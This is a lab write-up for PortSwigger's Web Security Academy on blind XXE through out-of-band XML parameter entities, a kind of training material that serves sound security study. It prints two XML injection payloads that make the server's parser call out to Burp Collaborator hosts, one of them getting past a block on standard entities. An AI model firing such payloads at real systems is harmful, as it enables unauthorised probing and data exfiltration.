---
title: "Blind XXE with Out-of-Band XML Parameter Entities | PortSwigger"
description: >-
  Blind XXE with Out-of-Band XML Parameter Entities notes for PortSwigger Web Security Academy labs, including exploitation workflow, payload testing, Burp Suite validation, and remediation context.
icon: file-code
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---
# Blind XXE with Out-of-Band XML Parameter Entities

### Blind XXE with Out-of-band Interaction via XML Parameter Entities

{% embed URL="https://portswigger.net/web-security/XXE/blind/lab-XXE-with-out-of-band-interaction-using-parameter-entities" %}

The  Check stock  feature of the lab analyzes XML entries. It **does not show** unexpected values and **locks** standard XML external entities on the server side.

** Objective**/
Exploit the XXE vulnerability blindly by forcing the XML parser to perform an external query (DNS / HTTP) to an OOB service (e.g. Burp Collaborator / Oastify) using a ** parameter entity**.

1/) Classic external entity (locked)

Payload sent — a system entity referenced from an external URL, then called from `<productId>`:

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [<!ENTITY myFile SYSTEM "https://h4m66g65x80x7bwj3ueflms990fr3hr6.oastify.com">]>
<stockCheck>
  <productId>
    &myFile;
  </productId>
  <storeId>
    1
  </storeId>
  </stockCheck>
```

**Observed result:** the server returns the error  "Entities are not allowed for security reasons"  — the declaration of conventional external entities is blocked.

<figure><img src="../../.gitbook/assets/{5613B489-FDD2-4751-9492-545DC89FAD97}.png" alt=""><figcaption></figcaption></figure>

2/) Attempt with parameter entity (OOB approach)

To bypass the blocking, we test the use of a ** parameter entity** — the declaration uses `%` and then injects its contents into the DTD:

{% code overflow="wrap" %}
```xml
<!DOCTYPE foo [<!ENTITY % myFile SYSTEM "https://s70h9r9g0j38amzu65hqoxvkcbi36vuk.oastify.com"> %myFile;]>
```
{% endcode %}

<figure><img src="../../.gitbook/assets/{894A66A0-64BD-4859-8B93-FC91B2A90CEF}.png" alt=""><figcaption></figcaption></figure>
